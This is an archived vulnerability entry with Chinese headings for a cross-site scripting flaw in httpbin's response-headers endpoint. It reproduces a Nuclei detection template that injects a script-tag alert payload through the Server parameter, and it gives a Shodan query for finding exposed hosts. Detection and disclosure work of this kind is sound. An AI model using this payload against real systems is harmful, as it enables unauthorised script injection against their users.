---
title: 'httpbin-contenttype-xss: HTTPBin - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: httpbin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/httpbin-contenttype-xss.yaml
biupoc_url: https://poc.biu.life/ti/_38nAcsSOrnOkbSK8vgiE2LxopBkXlwJJihEd0Zca1-ACJJ1ASikYW8STmITI99dfTI2wS4OQ43SmYxOVkR9gZWdsQDOT-fig8v9VW1WYQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/httpbin-contenttype-xss.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-HTTPBIN-14723357
- https://pentest-tools.com/vulnerabilities-exploits/httpbin-cross-site-scripting_26954
- https://github.com/postmanlabs/httpbin/issues/659
- https://github.com/mccutchen/go-httpbin/security/advisories/GHSA-528q-4pgm-wvg2
- https://advisories.gitlab.com/golang/github.com/mccutchen/go-httpbin/CVE-2025-45286/
- https://cvereports.hashnode.dev/ghsa-p4f6-h8jj-vfvf-go-httpbin-how-a-helpful-debugging-tool-became-an-xss-playground
- https://vulert.com/vuln-db/go-github-com-mccutchen-go-httpbin-186489
---

# httpbin-contenttype-xss: HTTPBin - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_38nAcsSOrnOkbSK8vgiE2LxopBkXlwJJihEd0Zca1-ACJJ1ASikYW8STmITI99dfTI2wS4OQ43SmYxOVkR9gZWdsQDOT-fig8v9VW1WYQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：httpbin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HTTPBin contains a cross-site scripting vulnerability which can allow an attacker to execute arbitrary script. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: httpbin-contenttype-xss

info:
  name: HTTPBin - Cross-Site Scripting
  author: ayushxtha
  severity: medium
  description: |
    HTTPBin contains a cross-site scripting vulnerability which can allow an attacker to execute arbitrary script. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://github.com/mccutchen/go-httpbin/security/advisories/GHSA-528q-4pgm-wvg2
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
    shodan-query: html:"httpbingo.org"
  tags: xss,httpbin,oss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/response-headers?Content-Type=text/html&Server=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"Server":'
          - '"<script>alert(document.domain)</script>"'
        condition: and

      - type: word
        part: content_type
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e14c25804c216c3c964640cba9ca09349a09c489604e3276f5f880fcd1a3ec75022100d76149eb0eee52cebf88b1d0c1e05dea919ba2a9347e48d02e811e5747ba26f6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_httpbin-contenttype-xss-httpbin-cross-site-scripting.yaml`](../../pocs/2025/2025_httpbin-contenttype-xss-httpbin-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/httpbin-contenttype-xss.yaml
- https://security.snyk.io/vuln/SNYK-PYTHON-HTTPBIN-14723357
- https://pentest-tools.com/vulnerabilities-exploits/httpbin-cross-site-scripting_26954
- https://github.com/postmanlabs/httpbin/issues/659
- https://github.com/mccutchen/go-httpbin/security/advisories/GHSA-528q-4pgm-wvg2
- https://advisories.gitlab.com/golang/github.com/mccutchen/go-httpbin/CVE-2025-45286/
- https://cvereports.hashnode.dev/ghsa-p4f6-h8jj-vfvf-go-httpbin-how-a-helpful-debugging-tool-became-an-xss-playground
- https://vulert.com/vuln-db/go-github-com-mccutchen-go-httpbin-186489
